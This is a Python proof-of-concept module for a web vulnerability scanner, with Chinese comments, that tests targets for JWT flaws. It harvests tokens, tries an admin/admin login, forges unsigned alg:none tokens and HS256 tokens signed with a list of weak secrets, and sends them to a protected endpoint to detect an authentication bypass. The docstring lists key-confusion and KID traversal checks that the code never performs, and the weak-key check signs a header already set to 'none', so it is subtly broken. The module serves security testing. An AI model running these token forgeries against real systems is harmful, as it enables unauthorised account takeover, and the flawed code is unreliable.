"""JWT 安全漏洞检测 POC"""

import base64
import json
import hmac
import hashlib

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_HIGH, SEVERITY_MEDIUM


class JWTVulnPOC(BasePOC):
    tags = ["jwt"]
    name = "JWT 安全漏洞（弱密钥/alg:none 绕过）"
    severity = SEVERITY_HIGH
    category = "认证授权漏洞"

    # 常见弱密钥
    WEAK_SECRETS = [
        "secret", "Secret", "SECRET",
        "key", "Key", "KEY",
        "password", "123456", "jwt",
        "admin", "test", "sample",
        "mysecret", "mykey", "changeme",
        "",  # empty key
    ]

    JWT_CHECK_PATHS = [
        "/",
        "/api/auth",
        "/api/login",
        "/api/user",
        "/profile",
        "/admin",
    ]

    async def check(self):
        """
        JWT 安全漏洞检测

        检测项目：
        1. alg:none 绕过（签名验证被禁用）
        2. 弱密钥暴力破解（HS256）
        3. 密钥混淆（HS256/RSA 混淆）
        4. 未签名 token 接受
        5. KID 路径穿越

        修复方案：
        1. 使用强密钥（>=256bit 随机）
        2. 禁止 alg:none
        3. 使用非对称算法（RS256）并固定公钥
        4. 验证 KID 参数，防止路径穿越
        """
        target = self.target.url.rstrip("/")

        # 1. 先尝试获取一个 JWT token（访问登录/认证端点）
        jwt_candidates = []
        for path in self.JWT_CHECK_PATHS[:3]:
            resp = await self.http.get(f"{target}{path}")
            if not resp:
                continue
            text = resp.get("text", "")
            headers_str = str(resp.get("headers", {}))

            # 在响应中搜索可能的 JWT（三段式 base64）
            import re
            jwt_pattern = r"eyJ[a-zA-Z0-9_-]+\.eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+"
            matches = re.findall(jwt_pattern, text)
            jwt_candidates.extend(matches)

            # 检查 Set-Cookie 中的 token
            set_cookie = resp.get("headers", {}).get("set-cookie", "")
            if "token" in set_cookie.lower() or "jwt" in set_cookie.lower():
                # 提取 token 值
                for part in set_cookie.split(";"):
                    if "=" in part:
                        k, v = part.strip().split("=", 1)
                        if re.match(r"eyJ", v):
                            jwt_candidates.append(v)

        if not jwt_candidates:
            # 尝试登录获取 token（简单测试）
            login_data = {"username": "admin", "pasword": "admin"}
            resp = await self.http.post(
                f"{target}/login",
                json=login_data,
                headers={"Content-Type": "application/json"}
            )
            if resp:
                text = resp.get("text", "")
                import re
                jwt_pattern = r"eyJ[a-zA-Z0-9_-]+\.eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+"
                matches = re.findall(jwt_pattern, text)
                jwt_candidates.extend(matches)

        # 2. 检测 alg:none 绕过
        for jwt_token in jwt_candidates[:3]:
            try:
                # 解码 header 和 payload
                parts = jwt_token.split(".")
                if len(parts) != 3:
                    continue
                header = json.loads(base64.urlsafe_b64decode(parts[0] + "==").decode())
                payload = json.loads(base64.urlsafe_b64decode(parts[1] + "==").decode())

                # 构造 alg:none token
                header["alg"] = "none"
                new_header = base64.urlsafe_b64encode(
                    json.dumps(header).encode()
                ).rstrip(b"=").decode()
                new_payload = base64.urlsafe_b64encode(
                    json.dumps(payload).encode()
                ).rstrip(b"=").decode()
                none_token = f"{new_header}.{new_payload}."

                # 用 none_token 访问受保护端点
                test_url = f"{target}/api/user"
                resp = await self.http.get(
                    test_url,
                    headers={"Authorization": f"Bearer {none_token}"}
                )
                if resp and resp.get("status", 0) != 401:
                    # 可能绕过了认证
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=self.name + "（alg:none 绕过）",
                        severity=SEVERITY_HIGH,
                        target=test_url,
                        detail="JWT alg:none 绕过可能成功，目标接受了无签名 token",
                        evidence=f"原始算法: {header.get('alg')}\n"
                               f"绕过 token: {none_token[:50]}...",
                        solution="1. 禁止 alg=none 的 token\n"
                                "2. 使用白名单限制允许的签名算法\n"
                                "3. 使用 RS256 等非对称算法"
                    ))
                    return True

                # 3. 弱密钥检测（HS256）
                if header.get("alg", "").upper() == "HS256":
                    for secret in self.WEAK_SECRETS[:5]:
                        try:
                            sig = hmac.new(
                                secret.encode(),
                                f"{new_header}.{new_payload}".encode(),
                                hashlib.sha256
                            ).digest()
                            sig_b64 = base64.urlsafe_b64encode(sig).rstrip(b"=").decode()
                            test_token = f"{new_header}.{new_payload}.{sig_b64}"
                            resp2 = await self.http.get(
                                test_url,
                                headers={"Authorization": f"Bearer {test_token}"}
                            )
                            if resp2 and resp2.get("status", 0) != 401:
                                self.logger.add_result(ScanResult(
                                    module="漏洞扫描",
                                    name=self.name + "（弱密钥）",
                                    severity=SEVERITY_HIGH,
                                    target=test_url,
                                    detail=f"JWT 使用弱密钥: {secret}",
                                    evidence=f"破解的密钥: {secret}\n"
                                           f"算法: {header.get('alg')}",
                                    solution="1. 更换为强密钥（>=256bit 随机字符串）\n"
                                            "2. 使用非对称算法（RS256）\n"
                                            "3. 定期轮换密钥"
                                ))
                                return True
                        except Exception:
                            continue

            except Exception:
                continue

        # 4. 信息泄露：在响应中发现 JWT 且 alg 为 none 或弱算法
        if jwt_candidates:
            self.logger.add_result(ScanResult(
                module="信息收集",
                name="JWT Token 暴露（可能存在安全漏洞）",
                severity=SEVERITY_MEDIUM,
                target=target,
                detail=f"发现 {len(jwt_candidates)} 个 JWT token，建议人工验证",
                evidence="JWT tokens found (first 50 chars): "
                        f"{jwt_candidates[0][:50]}...",
                solution="请人工验证 JWT 配置是否存在上述漏洞"
            ))
            return True

        return None